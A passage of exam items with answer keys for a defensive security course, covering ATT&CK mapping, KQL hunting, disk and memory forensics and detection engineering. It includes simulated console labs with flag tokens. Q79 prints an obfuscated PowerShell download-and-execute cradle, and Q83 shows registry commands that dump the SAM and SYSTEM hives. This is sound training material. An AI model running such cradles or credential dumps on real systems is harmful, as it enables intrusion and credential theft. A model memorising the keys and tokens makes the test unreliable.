      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "T1218.011 belongs to Execution (with heavy Defense Evasion character) — rundll32 executes an export; nothing about it persists across reboots. Placing it in 'Execution & Persistence' mislabels the phase and would let the coverage review credit a persistence control that was never exercised. T1566.001 is squarely Initial Access, T1053.005 is a canonical Persistence (and Execution) technique, and T1003.001 is Credential Access — its phase is correct.",
      },
    },
    // ---- Q70 kql parse ----
    {
      idx: 70,
      type: "mcq",
      domain: "Sigma & KQL Hunting",
      points: 10,
      prompt:
        "In advanced hunting you must extract the encoded payload out of `powershell.exe -enc <blob>` command lines into its own column. Which operator does that without regex?",
      options: [
        "project — it can only select columns that already exist.",
        "extend — it computes new columns but cannot extract substrings by itself.",
        "split — it breaks a column into an array on a delimiter, losing the prefix context.",
        "parse — `| parse ProcessCommandLine with * '-enc ' encoded` pulls the text following the literal into a new column using positional wildcards.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "parse is the structured-extraction operator: literals and wildcards describe the shape, and the named parts become columns — no regex syntax, and kind=regex/kind=relaxed variants exist when you need them. The extracted column then feeds downstream logic (length stats, decoding pipelines, frequency analysis on the blobs), which no combination of project/extend/split can express as cleanly.",
      },
    },
    // ---- Q71 srum exfil quantification ----
    {
      idx: 71,
      type: "mcq",
      domain: "Digital Forensics",
      points: 10,
      prompt:
        "You must quantify how much data a compromised Windows 10 laptop exfiltrated LAST MONTH, but the EDR's network logs have long since rotated. Which forensic artifact answers this?",
      options: [
        "SRUM (SRUDB.dat) — the System Resource Usage Monitor database records per-application resource usage including network bytes over time, surviving long after application logs rotate.",
        "Prefetch — it stores run counts and loaded modules but nothing about traffic volume.",
        "ShimCache — file existence records only.",
        "USN journal — file-system operations without per-application network byte counts.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "SRUM is an ESE database Windows populates with per-app resource accounting (network bytes sent/received, among others), typically holding a month or more of history — exactly the artifact you reach for when the question is 'how much data did this application move, and when'. Prefetch/ShimCache/USN answer different questions entirely (execution, existence, file operations).",
      },
    },
    // ---- Q72 4724 semantics ----
    {
      idx: 72,
      type: "mcq",
      domain: "Telemetry & Logging",
      points: 10,
      prompt:
        "A domain controller logs at 03:12 local time:\n\n" +
        "    4724  An attempt was made to reset an account's password.\n" +
        "          Target Account: svc_jenkins   Subject: CORP\\w.voss   Workstation: WKS-1187\n\n" +
        "What does 4724 tell you that 4720 and 4740 don't?",
      options: [
        "Nothing distinct — 4720 is the password-reset event and 4724 the account-creation event; the two are interchangeable in practice.",
        "4724 records a password reset performed by someone other than the account owner — combined with context (off-hours, non-owner resetting a service account) it is a classic account-takeover/persistence signal (T1098), whereas 4720 is account creation and 4740 is lockout.",
        "4724 is only generated by password-spraying tools, so its presence proves an attack.",
        "4724 means the reset failed; successful resets log 4738 instead.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Each account-management event carries its own semantics: 4720 create, 4724 reset (by a third party), 4726 delete, 4740 lockout, 4738 user-account changed (the broader change event). The hunt value of 4724 is the triple it exposes — WHO reset WHOSE password, from WHERE — which is why off-hours resets of service accounts by non-owners are a high-signal correlation despite 4724 firing legitimately thousands of times a day in a real enterprise.",
      },
    },
    // ---- Q73 dll side-loading ----
    {
      idx: 73,
      type: "mcq",
      domain: "Malware Analysis",
      points: 10,
      prompt:
        "Correlating Sysmon EID 1 and EID 7 from an endpoint:\n\n" +
        "    EID 1  Image: C:\\Program Files\\Nordwind Viewpoint\\viewpoint.exe\n" +
        "           (signed, EV certificate, verified)\n" +
        "    EID 7  ImageLoaded: C:\\Program Files\\Nordwind Viewpoint\\version.dll\n" +
        "           Signed: FALSE   Hash: previously unseen\n\n" +
        "What is the correct interpretation?",
      options: [
        "Normal plugin architecture — vendors routinely ship unsigned helper DLLs beside their binaries.",
        "The vendor's EV certificate was revoked after signing.",
        "Classic DLL side-loading (T1574.002): the signed executable loads version.dll by name from its own writable directory, and the unsigned DLL placed there hijacks the search order to execute inside the trusted process.",
        "DLL shadowing over the network — check UNC paths in the loader's configuration.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "version.dll is a KnownDLLs-adjacent name that applications frequently load lazily: dropping an unsigned version.dll into the application directory makes the signed binary load the attacker's code into its own (trusted, whitelisted) process. The detection signature is exactly this mismatch — signed parent path, unsigned side-loadable DLL name, in-process load. Legitimate vendors do ship unsigned helpers, which is why the signal is tuned on known side-loadable names rather than unsigned modules in general.",
      },
    },
    // ---- Q74 TTP-level hunt ----
    {
      idx: 74,
      type: "mcq",
      domain: "Threat Hunting Methodology",
      points: 10,
      prompt:
        "Which of these hunt queries operates at the TTP level (the apex of the Pyramid of Pain) rather than the indicator level?",
      options: [
        "DeviceProcessEvents | where SHA1 == 'ab91f0c4d2e5...'",
        "DeviceNetworkEvents | where RemoteIP in ('10.203.44.9','10.203.44.10')",
        "DeviceNetworkEvents | where RemoteUrl has 'cdn-metrics.example'",
        "DeviceProcessEvents | where InitiatingProcessFileName in~ ('winword.exe','excel.exe','powerpnt.exe') and FileName in~ ('powershell.exe','wscript.exe','mshta.exe') — a behavioral pattern (Office applications spawning script interpreters) that any hash, IP or domain variant of the tradecraft still trips.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The first three bind to mutable indicators — a recompiled binary, new infrastructure or a rotated domain evades each one at near-zero adversary cost. The fourth encodes the tradecraft itself: the parent-child relationship between Office applications and interpreters, which the adversary must redesign software to change. Indicator hunts still matter (they're cheap and precise for known campaigns), but durable coverage is behavioral.",
      },
    },
    // ---- Q75 PRACTICAL disk forensics fls/icat ----
    {
      idx: 75,
      type: "practical",
      domain: "Digital Forensics",
      points: 30,
      prompt: "IN-CONSOLE LAB — recover a deleted staging note from a disk image.",
      brief:
        "Case NW-4412: a disk image of a compromised logistics clerk's workstation is mounted on the forensics workstation, and the Sleuth Kit wrappers on this box expose file listing and inode extraction. The intruder deleted a staging note from the user's Documents folder after using it.",
      task:
        "List the image contents including deleted entries, recover the deleted staging note by its inode, and submit the token it contains.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "Case NW-4412: a disk image of a compromised logistics clerk's workstation is mounted on the forensics workstation, and the Sleuth Kit wrappers on this box expose file listing and inode extraction. The intruder deleted a staging note from the user's Documents folder after using it.",
        task:
          "List the image contents including deleted entries, recover the deleted staging note by its inode, and submit the token it contains.",
        format: "rtd{snake_case_words}",
        env: {
          host: "forensics-ws",
          user: "forensic",
          os: "Ubuntu 22.04 (forensics workstation)",
          motd: "forensics-ws — TSK tooling (simulated wrappers)",
          files: {
            "/home/forensic/README.md":
              "# CASE NW-4412 — disk forensics\n" +
              "\n" +
              "Image: /cases/nw-4412/ (NTFS, acquired 2025-03-11 22:04Z)\n" +
              "\n" +
              "Tooling on this box wraps the Sleuth Kit:\n" +
              "  List files (deleted entries are marked with *):\n" +
              "      fls -r -p /cases/nw-4412\n" +
              "  Extract a file by inode:\n" +
              "      icat /cases/nw-4412 <inode>\n" +
              "\n" +
              "A staging note the intruder wrote in jdoe's Documents folder was\n" +
              "deleted after use. Recover it and submit the token it contains.",
            "/home/forensic/case-notes.txt":
              "Subject account: jdoe (logistics clerk, WKS-4412 unrelated —\n" +
              "this is the NW-4412 workstation image).\n" +
              "Timeline so far: invoice phishing 2025-03-10, beaconing from\n" +
              "09:20Z on 2025-03-11, staging suspected on the same day.",
            "/home/forensic/evidence-log.txt":
              "2025-03-11 22:04Z  acquired nw-4412 (E01 -> raw), sha256 on file\n" +
              "2025-03-11 22:31Z  verified image digest against acquisition record\n" +
              "chain of custody: evidence locker L2, analyst forensic",
            "/home/forensic/tools/README.txt":
              "fls and icat on this workstation are wrappers around the Sleuth\n" +
              "Kit binaries; they accept exactly the paths shown in the case\n" +
              "README. fls marks deleted entries with a leading *.",
            "/home/forensic/.bash_history":
              "fls -r -p /cases/nw-4412\n" +
              "icat /cases/nw-4412 1188",
          },
          commands: {
            "fls -r -p /cases/nw-4412":
              "d/d 3:\t$OrphanFiles\n" +
              "r/r 4:\t$AttrDef\n" +
              "r/r 8:\t$LogFile\n" +
              "r/r 8801:\tUsers/jdoe/Documents/invoice-9932.xlsm\n" +
              "r/r 8804:\tUsers/jdoe/Downloads/setup_legit.exe\n" +
              "r/r 1188:\tUsers/jdoe/AppData/Local/Temp/updater.log\n" +
              "r/r * 2247:\tUsers/jdoe/Documents/!!staging.txt\n" +
              "r/r * 2249:\tUsers/jdoe/Documents/~backup.tmp\n" +
              "r/r 2261:\tWindows/Prefetch/MSHTA.EXE-A1B2C3D4.pf\n" +
              "r/r 2262:\tWindows/Prefetch/CMD.EXE-89D2F0B1.pf\n" +
              "r/r 2263:\tWindows/Prefetch/RUNDLL32.EXE-B1D2A3C4.pf",
            "icat /cases/nw-4412 2247":
              "-- recovered: Users/jdoe/Documents/!!staging.txt (deleted) --\n" +
              "staging host: 10.44.19.7:8443\n" +
              "operator note: second hop via logistics VPN profile\n" +
              "token: rtd{icat_recovered_staging}\n" +
              "-- end of recovered content --",
            "icat /cases/nw-4412 2249":
              "-- recovered: Users/jdoe/Documents/~backup.tmp (deleted) --\n" +
              "4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00\n" +
              "(truncated binary content — MZ header followed by packed data,\n" +
              " no plaintext strings; queued for the RE queue)",
            "icat /cases/nw-4412 1188":
              "2025-03-11 09:31:02  checkin ok (cdn-metrics.example)\n" +
              "2025-03-11 09:35:02  checkin ok (cdn-metrics.example)\n" +
              "2025-03-11 09:39:02  checkin ok (cdn-metrics.example)",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{icat_recovered_staging}"],
        explain:
          "fls lists the live filesystem plus deleted entries (marked with *): inode 2247 is the deleted !!staging.txt in jdoe's Documents. icat extracts the file's remaining content by inode, recovering the staging host, the VPN note and the token — deleted content survives in the image until its clusters are reused, which is why acquisition happens before remediation. The ~backup.tmp (2249) is the decoy: deleted too, but packed binary content with no token.",
      },
    },
    // ---- Q76 netscan pool scanning ----
    {
      idx: 76,
      type: "mcq",
      domain: "Memory Forensics",
      points: 10,
      prompt:
        "windows.netscan on your image shows an established socket to 10.203.11.9:8443 owned by updchk.exe — but the live netstat output captured on the host an hour before imaging does not show it. How is that possible?",
      options: [
        "netscan pool-scans physical memory for socket objects (via pool tags), so it recovers closed, freed or hidden sockets that a live netstat snapshot never showed — and the live capture and the memory image are different moments in time anyway.",
        "netstat is incapable of showing established connections on Windows — it only lists listeners.",
        "The socket belonged to another user's session, and netstat hides other sessions.",
        "netscan fabricates plausible sockets when symbol tables are missing — treat it as unverified.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "netscan is a pool-scanner: it walks physical memory looking for TCP endpoint/listener structures rather than reading the OS's live socket table. That recovers connections that were closed and freed before imaging (and anything deliberately hidden from live APIs). netstat shows listeners and established connections fine — the discrepancy is a timing and methodology difference, which is exactly why memory evidence often outlives live-response evidence.",
      },
    },
    // ---- Q77 emulation plan contents multi ----
    {
      idx: 77,
      type: "multi",
      domain: "Adversary Emulation",
      points: 10,
      prompt:
        "You are drafting EMU-77's emulation plan document. Select every element a professional plan contains (select all that apply).",
      options: [
        "The intel-derived technique list with ATT&CK IDs and a citation for each (sample, report or incident reference).",
        "Every technique in the ATT&CK Enterprise matrix, so nothing is missed.",
        "Step-by-step procedures: the exact commands/artifacts per step plus the expected telemetry each step should generate.",
        "The target organization's perimeter firewall rule export, pasted verbatim.",
        "Success and measurement criteria: what counts as detected, prevented, or no-signal, and how results will be recorded.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "A plan is a test protocol: threat model (techniques + citations), procedure (exact steps and expected observables), and measurement (verdict criteria and recording method). Pasting the full ATT&CK matrix inverts the logic — the plan is supposed to be a prioritized subset derived from intel — and firewall rule exports are engagement-relevant data that belongs in scoping documents, not in a technique plan.",
      },
    },
    // ---- Q78 alert enrichment ----
    {
      idx: 78,
      type: "mcq",
      domain: "Detection Engineering",
      points: 10,
      prompt:
        "An alert fires: 'rare parent — excel.exe spawned powershell.exe'. As the detection engineer on triage rotation, what is the best single enrichment step?",
      options: [
        "VirusTotal the excel.exe hash and close the alert if the binary is clean.",
        "Pull the child's full command line (encoded? download cradle?), the workbook's origin (mail attachment vs corporate SharePoint) and the parent's signed publisher — the verdict lives in the combination, and a clean excel.exe says nothing about what the macro-driven child was asked to do.",
        "Auto-escalate every occurrence of the alert to incident response.",
        "Blacklist excel.exe fleet-wide and treat future spawns as blocked.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The alert pattern is about behavior, not binaries: Office applications have no business spawning interpreters, so the enrichment must recover the child's intent (command line shape, download target), the document provenance and the parent context. VT on the parent binary is a category error — Excel is legitimately clean in every one of these incidents. Blanket escalation burns goodwill on FPs, and blocking Excel is not a serious option.",
      },
    },
    // ---- Q79 SCENARIO powershell reversal ----
    {
      idx: 79,
      type: "scenario",
      domain: "Malware Analysis",
      points: 20,
      prompt:
        "HANDS-ON — de-obfuscate the stager's download target.",
      scenario: {
        brief:
          "A legacy stager sample recovered from a logistics-sector incident builds its fetch URL at runtime. The sandbox execution was prevented, so you have the decompiled script only.",
        artifacts: [
          {
            name: "stager.ps1 (decompiled)",
            body:
              "$p   = \"9.55.302.01\"\n" +
              "$srv = -join ($p[-1..-$p.Length])\n" +
              "$u   = \"http://\" + $srv + \"/p.js\"\n" +
              "IEX (New-Object Net.WebClient).DownloadString($u)",
          },
          {
            name: "analyst margin note",
            body:
              "-join ($p[-1..-$p.Length]) indexes the string from its LAST character\n" +
              "down to its FIRST — i.e. it emits $p reversed, character by character.",
          },
        ],
        task:
          "Reconstruct the exact URL passed to DownloadString and submit it.",
        format: "The full URL, e.g. http://10.0.0.1/a.js",
      },
      answer: {
        type: "input",
        accepted: ["http://10.203.55.9/p.js", "10.203.55.9/p.js"],
        explain:
          "Reversing \"9.55.302.01\" character-by-character yields \"10.203.55.9\", so the fetch target is http://10.203.55.9/p.js. String-reversal tricks defeat naive string-scanning and sometimes regex-based extraction of indicators; the analyst answer is manual reconstruction, and the at-scale answer is normalizing/deobfuscating script content in the detection pipeline (script block logging captures the post-IEX form) rather than trusting literal strings.",
      },
    },
    // ---- Q80 gap ownership ----
    {
      idx: 80,
      type: "mcq",
      domain: "Purple Team Operations",
      points: 10,
      prompt:
        "Purple exercise EX-88 closes with three coverage gaps (one no-signal technique, one detection-that-fires-late, one missing telemetry source). Who owns the follow-up, and in what form?",
      options: [
        "The red team lead — operators understand the techniques best, so they should write the detections too.",
        "Whoever is on shift when the debrief lands; gaps go into the general SOC backlog unstructured.",
        "Detection engineering owns each gap as a tracked ticket — ATT&CK ID, required telemetry source, proposed rule or correlation, and validation criteria naming the atomic test that proves closure — with the next exercise re-running the same techniques as the acceptance test.",
        "IT operations — coverage gaps are infrastructure tickets, since all gaps trace to missing agents.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Gaps are engineering work items with owners and acceptance criteria: the technique ID states the threat, the telemetry source states the dependency, the rule states the fix, and the atomic test states the proof. Red team writing detections conflates roles and loses the adversarial perspective that makes the loop work; an unstructured backlog is where findings go to die; and not every gap is an agent problem — some are rules that exist but don't fire.",
      },
    },
    // ---- Q81 attack evaluations ----
    {
      idx: 81,
      type: "mcq",
      domain: "Adversary Emulation",
      points: 10,
      prompt:
        "What do the MITRE ATT&CK Evaluations actually measure?",
      options: [
        "Vendor marketing claims, self-attested through a questionnaire.",
        "Pure prevention rates against a commodity-malware corpus.",
        "Compliance posture against CIS benchmarks and regulatory frameworks.",
        "How participating security products detect, alert on and make visible the behaviors of emulated adversary campaigns in a standardized lab — with detection, prevention and telemetry-only visibility reported as separate outcome categories.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The Evaluations emulate real adversary behavior chains (built with the adversary-emulation tooling MITRE also maintains) against participating products, then score the OUTCOMES: whether each behavior was detected, whether it was modified/blocked, and what telemetry was available. The distinction matters — prevention without detection means blind trust in a control that will eventually fail, and the evaluations deliberately report those categories separately rather than producing a single 'protection' number.",
      },
    },
    // ---- Q82 SCENARIO hunt from report ----
    {
      idx: 82,
      type: "scenario",
      domain: "Threat Hunting Methodology",
      points: 20,
      prompt:
        "HANDS-ON — turn a threat report into the first hunt query.",
      scenario: {
        brief:
          "A vendor report on GREYHOUND landed this morning. Before you write a single query, you inventory what your environment can actually see.",
        artifacts: [
          {
            name: "vendor report excerpt (GREYHOUND)",
            body:
              "Persistence (high confidence, multiple incidents):\n" +
              "  GREYHOUND establishes persistence via scheduled tasks whose actions\n" +
              "  execute binaries staged under C:\\ProgramData\\ with 8.3-style names\n" +
              "  (e.g. UPD982~1.EXE). Tasks are created with schtasks /create /ru SYSTEM\n" +
              "  within minutes of initial access.",
          },
          {
            name: "your data source catalog",
            body:
              "SOURCE                                        RETENTION   NOTES\n" +
              "Windows Security 4698 (scheduled task created)  90 days    fleet-wide\n" +
              "Sysmon EID 1  (process creation)               90 days    full command lines\n" +
              "Sysmon EID 11 (file create)                    30 days    paths captured\n" +
              "Sysmon EID 13 (registry value set)             30 days    paths captured\n" +
              "no application allow-listing data              —         not collected",
          },
        ],
        task:
          "Which hunt should run FIRST?",
        format: "Pick one option.",
      },
      options: [
        "Sysmon EID 11 file creates under C:\\ProgramData\\ — direct match to the staging behavior.",
        "A fleet-wide scan of every scheduled-task XML file on disk — reads the source of truth directly.",
        "Security 4698 for task creations whose action references ProgramData paths, pivoting to Sysmon EID 1 for the creating process — 4698 covers the full 90-day window with fleet-wide collection, unlike the 30-day EID 11 source, and task creation is the report's earliest, most reliable observable.",
        "Sysmon EID 13 for Run-key writes — persistence is persistence, the specific mechanism doesn't matter.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The report's core observable is task CREATION, and 4698 is purpose-built for it with the longest retention in your catalog (90 days vs 30 for EID 11) — so it both matches the behavior and reaches furthest back in time. EID 11 would work but loses two-thirds of the window; disk scans are not telemetry and don't scale fleet-wide; and Run keys are a different persistence mechanism entirely (T1547.001, not T1053.005).",
      },
    },
    // ---- Q83 reg save SAM ----
    {
      idx: 83,
      type: "mcq",
      domain: "MITRE ATT&CK Mapping",
      points: 10,
      prompt:
        "Fleet telemetry shows, minutes apart:\n\n" +
        "    reg.exe save HKLM\\SAM C:\\Temp\\sam.hive\n" +
        "    reg.exe save HKLM\\SYSTEM C:\\Temp\\sys.hive\n" +
        "    (both files then pulled over an SMB share)\n\n" +
        "Which sub-technique is this, and why the SYSTEM hive too?",
      options: [
        "T1003.002 (SAM): the SAM hive holds the local account hashes, but they are encrypted with the bootkey stored in the SYSTEM hive — the attacker needs both to decrypt offline.",
        "T1003.004 (LSA Secrets): the SAM is a decoy; the real secrets live in SYSTEM.",
        "T1003.003 (NTDS): reg.exe is a wrapper that also touches ntds.dit.",
        "T1552.002 (Credentials in Registry): any reg.exe save operation maps here.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Offline SAM harvesting is T1003.002: dump HKLM\\SAM (the hashes) and HKLM\\SYSTEM (the bootkey that decrypts them), then crack or use them offline. T1552.002 covers credentials exposed IN the registry (autologon entries, saved credentials), not volume extraction of the SAM database — a subtle but real mapping difference that changes which detection applies (reg.exe save vs registry-value reads).",
      },
    },
    // ---- Q84 safe exfil emulation ----
    {
      idx: 84,
      type: "mcq",
      domain: "Adversary Emulation",
      points: 10,
      prompt:
        "EMU-77's plan includes 'exfiltrate 2 GB of business documents from the file server' as a step. What is the accepted safe-emulation substitution?",
      options: [
        "Run it exactly as written — it's only emulation, so real data exposure doesn't count.",
        "Exfiltrate synthetic or canary data of realistic type and size, from an isolated staging copy to a controlled sink (owned, sinkhole-style destination), with volumes pre-agreed in the rules of engagement — preserving the network and DLP observables without ever moving real business data.",
        "Skip exfiltration entirely — there is nothing detection-relevant to measure.",
        "Compress and encrypt the data first so it 'doesn't look like' real business data.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "What the detections see is shape: volume over time, protocol, destination pattern, transfer duration. Synthetic data of realistic size and type produces the same observables with none of the liability — that is the whole trick of safe exfiltration emulation, and it must be agreed in the RoE beforehand (volume caps, destination ownership, abort conditions). Skipping the step loses DLP/egress analytics coverage, and encrypting real data still exfiltrates real data.",
      },
    },
    // ---- Q85 PRACTICAL coverage report via sudo ----
    {
      idx: 85,
      type: "practical",
      domain: "MITRE ATT&CK Mapping",
      points: 30,
      prompt: "IN-CONSOLE LAB — root-only coverage report from a purple exercise.",
      brief:
        "Exercise EX-88 is over and the per-technique coverage report was generated root-only because it embeds exercise tokens. Three techniques were exercised; one of them executed cleanly with NO signal anywhere — not blocked, no rule fired, no telemetry even collected. You are on the tier-2 console with sudo.",
      task:
        "Run the report tool, identify the technique that executed with no signal, and submit the remediation-ticket token for that coverage gap.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "Exercise EX-88 is over and the per-technique coverage report was generated root-only because it embeds exercise tokens. Three techniques were exercised; one of them executed cleanly with NO signal anywhere — not blocked, no rule fired, no telemetry even collected. You are on the tier-2 console with sudo.",
        task:
          "Run the report tool, identify the technique that executed with no signal, and submit the remediation-ticket token for that coverage gap.",
        format: "rtd{snake_case_words}",
        env: {
          host: "soc-tier2",
          user: "analyst",
          os: "Ubuntu 22.04 (SOC tier-2 console)",
          motd: "soc-tier2 — EX-88 debrief console (simulated)",
          files: {
            "/home/analyst/README.txt":
              "EX-88 debrief — coverage review\n" +
              "===============================\n" +
              "The per-technique coverage report is generated root-only because it\n" +
              "embeds exercise tokens. Run it with:\n" +
              "    sudo /opt/purple/report EX-88\n" +
              "Three techniques were exercised. Exactly ONE executed cleanly with\n" +
              "NO detection signal anywhere (not blocked, no rule fired, and in\n" +
              "this case not even collected). The remediation ticket for THAT gap\n" +
              "carries the token — submit it.",
            "/home/analyst/ex88-plan.md":
              "EX-88 techniques (executed 2025-03-11):\n" +
              "  T1003.001  LSASS dump via comsvcs MiniDump        (target DC01)\n" +
              "  T1059.001  encoded PowerShell stager              (target WKS-2210)\n" +
              "  T1053.005  scheduled-task persistence             (target WKS-1187)",
            "/home/analyst/detection-inventory.md":
              "Active detections at exercise time:\n" +
              "  SIG-LSASS-07   rundll32 + comsvcs MiniDump pattern (Sigma, 4688)\n" +
              "  SIG-PS-ENC-01  encoded PowerShell (Sigma, 4104 + 4688)\n" +
              "  SIG-SCHTASK-02 schtasks.exe /create with ProgramData actions (4688)\n" +
              "  EDR-BLOCK-01   LSASS handle from unsigned binaries (prevention)\n" +
              "Caveat from collection team: WKS-1187 has NO Sysmon and only\n" +
              "baseline Security auditing — process/command-line auditing OFF\n" +
              "(known gap CT-112, not yet remediated).",
            "/home/analyst/ex88-lessons.md":
              "- A1's standalone dumper was prevented (EDR) — prevention is\n" +
              "  coverage, but only prevention.\n" +
              "- Distinguish carefully in the report: PREVENTED means the action\n" +
              "  did not complete; DETECTED means a named rule fired; NO SIGNAL\n" +
              "  means execution succeeded and nothing observed it.\n" +
              "- Token-bearing remediation tickets are listed per technique.",
            "/home/analyst/.bash_history":
              "cat ex88-plan.md\n" +
              "sudo /opt/purple/report EX-88",
          },
          commands: {
            "sudo /opt/purple/report":
              "usage: sudo /opt/purple/report <exercise-id>\n" +
              "report content is root-only — exercise tokens are embedded.\n" +
              "known exercise ids: EX-88",
            "sudo /opt/purple/report EX-88":
              "EX-88 COVERAGE REPORT (generated 2025-03-11 10:44Z)\n" +
              "------------------------------------------------------------\n" +
              "T1003.001  comsvcs MiniDump on DC01\n" +
              "  execution: SUCCESS (dump file write confirmed 08:01:18Z)\n" +
              "  detection: SIG-LSASS-07 fired 08:01:18Z (rule match)\n" +
              "  prevention: EDR-BLOCK-01 blocked only the A1 standalone variant\n" +
              "  verdict: DETECTED — coverage OK, prevention partial\n" +
              "\n" +
              "T1059.001  encoded PowerShell stager on WKS-2210\n" +
              "  execution: SUCCESS (stager ran 08:41:58Z)\n" +
              "  detection: SIG-PS-ENC-01 fired 08:42:33Z (4 hits)\n" +
              "  verdict: DETECTED — coverage OK\n" +
              "\n" +
              "T1053.005  scheduled task 'OneDriveSyncUpdate' on WKS-1187\n" +
              "  execution: SUCCESS (task present at 08:44:10Z)\n" +
              "  detection: NONE — SIG-SCHTASK-02 requires 4688 command lines,\n" +
              "              which WKS-1187 does not collect (CT-112); EID 4698\n" +
              "              also absent: task auditing subcategory disabled\n" +
              "  prevention: NONE (no EDR on WKS-1187)\n" +
              "  verdict: EXECUTED, NO SIGNAL — full coverage gap\n" +
              "  remediation ticket CT-219: enable 'Audit Process Creation' +\n" +
              "    command-line policy and task auditing on the WKS fleet;\n" +
              "    token: rtd{schedtask_coverage_gap}\n" +
              "------------------------------------------------------------",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{schedtask_coverage_gap}"],
        explain:
          "Reading the report row by row: T1003.001 executed AND was detected (SIG-LSASS-07); T1059.001 executed AND was detected (SIG-PS-ENC-01); T1053.005 executed with NO signal — the rule that should catch it (SIG-SCHTASK-02) depends on 4688 command-line telemetry that WKS-1187 never collected, and even 4698 task auditing was off. The gap is a collection gap, not a logic bug, and its remediation ticket CT-219 carries the token. Distinguishing detected / prevented / no-signal is the core bookkeeping skill the exercise drills.",
      },
    },
    // ---- Q86 pysigma pipelines ----
    {
      idx: 86,
      type: "mcq",
      domain: "Sigma & KQL Hunting",
      points: 10,
      prompt:
        "You convert a Sigma rule to a Splunk/Elastic backend with pySigma. What do processing pipelines contribute to the conversion?",
      options: [
        "They encrypt rule logic for transport to the SIEM's API.",
        "They rewrite the YAML into JSON so the SIEM can store it.",
        "Backend-specific transformations — mapping universal Sigma field names (EventID, Image, CommandLine) onto the target schema (e.g. winlog.event_id, event.code) and normalizing values — so one rule converts correctly to many backends without hand-editing per destination.",
        "They download the latest rule set from the SigmaHQ repository.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "pySigma's architecture separates backends (query syntax generation) from processing pipelines (field/value mapping and transformations). Without the right pipeline, a rule converts syntactically but matches the wrong fields — the classic 'rule deployed, zero hits, no error' failure. The pipeline is also where teams encode their own schema drift (custom Sysmon naming, CSPM-normalized fields).",
      },
    },
    // ---- Q87 dns exfil sources multi ----
    {
      idx: 87,
      type: "multi",
      domain: "Telemetry & Logging",
      points: 10,
      prompt:
        "You are building a DNS-tunneling exfiltration hunt. Select every telemetry source that reveals WHAT was queried (names, not just IPs) (select all that apply).",
      options: [
        "Sysmon EID 22 — client-side DNS query events with QueryName and the requesting process.",
        "Zeek dns.log (or equivalent full-packet DNS sensors) — every observed query with source and answers.",
        "DHCP server lease logs — they map MACs to IPs over time.",
        "Windows DNS Server analytical/audit logging — the recursive resolver's view of every query it received.",
        "Windows Firewall pfirewall.log — permitted/denied sessions as IP and port tuples.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "Three independent views of query names: the endpoint client (Sysmon 22, with process attribution), the network sensor (Zeek, protocol-level, includes non-Windows clients) and the resolver itself (DNS server logging, covers everything that reached it). DHCP logs and firewall logs operate below the DNS layer — addresses and sessions, never the queried names — which is why name-based hunting dies when only those two are collected.",
      },
    },
    // ---- Q88 anti-sandbox gate ----
    {
      idx: 88,
      type: "mcq",
      domain: "Malware Analysis",
      points: 10,
      prompt:
        "A banking trojan shows completely clean behavior in your automated sandbox (no processes, no network), but a victim's EDR recorded the full malicious chain for the SAME hash. The sample most likely gates on what, and what is the countermeasure?",
      options: [
        "UPX packing — unpack it statically and the behavior will appear in the sandbox too.",
        "Excessive file size — the sandbox times out before the sample starts.",
        "Missing administrator rights in the analysis VM.",
        "Interactive/environmental anti-sandbox checks — requiring real mouse movement, specific screen geometry or user interaction before the payload decrypts (T1497-style evasion) — counter with human-in-the-loop detonation, interaction simulation, longer observation windows and environment realism.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Virtualization/sandbox-evasion gates (T1497) that require human input are specifically designed to produce exactly this split: clean automated run, malicious real-world run. Packing alone doesn't explain it (the sandbox would still execute the unpacking stub); timeouts and privileges produce crashes or errors, not clean-looking silence. The professional answer is layered detonation: automated first for coverage, interactive/manual detonation for samples suspected of gating.",
      },
    },
    // ---- Q89 SCENARIO usn rename chain ----
    {
      idx: 89,
      type: "scenario",
      domain: "Digital Forensics",
      points: 20,
      prompt:
        "HANDS-ON — trace a file through its rename chain in the USN journal.",
      scenario: {
        brief:
          "You pulled the USN Change Journal from the compromised laptop's volume. Two files were created seconds apart in the same directory (parent FRN 4781); the intruder renamed both. You must report the final name of a specific file record.",
        artifacts: [
          {
            name: "$UsnJrnl:$J excerpt",
            body:
              "USN     FRN   PFRN  Reason                Name\n" +
              "0xa41   8801  4781  FILE_CREATE           ~9f3a.tmp\n" +
              "0xa42   8801  4781  DATA_EXTEND           ~9f3a.tmp\n" +
              "0xa43   8802  4781  FILE_CREATE           ~df21.tmp\n" +
              "0xa44   8801  4781  RENAME_OLD_NAME       ~9f3a.tmp\n" +
              "0xa45   8801  4781  RENAME_NEW_NAME       Inv_9932.xlsm\n" +
              "0xa46   8802  4781  RENAME_OLD_NAME       ~df21.tmp\n" +
              "0xa47   8802  4781  RENAME_NEW_NAME       cache.bin\n" +
              "0xa48   8801  4781  RENAME_OLD_NAME       Inv_9932.xlsm\n" +
              "0xa49   8801  4781  RENAME_NEW_NAME       invoice-9932.xlsm\n" +
              "0xa4a   8802  4781  FILE_DELETE           cache.bin",
          },
        ],
        task:
          "Trace file record 8801 through its COMPLETE rename chain and submit its FINAL name (the sibling record 8802 ends up deleted).",
        format: "A file name, e.g. report_final.xlsx",
      },
      answer: {
        type: "input",
        accepted: ["invoice-9932.xlsm", "invoice_9932.xlsm"],
        explain:
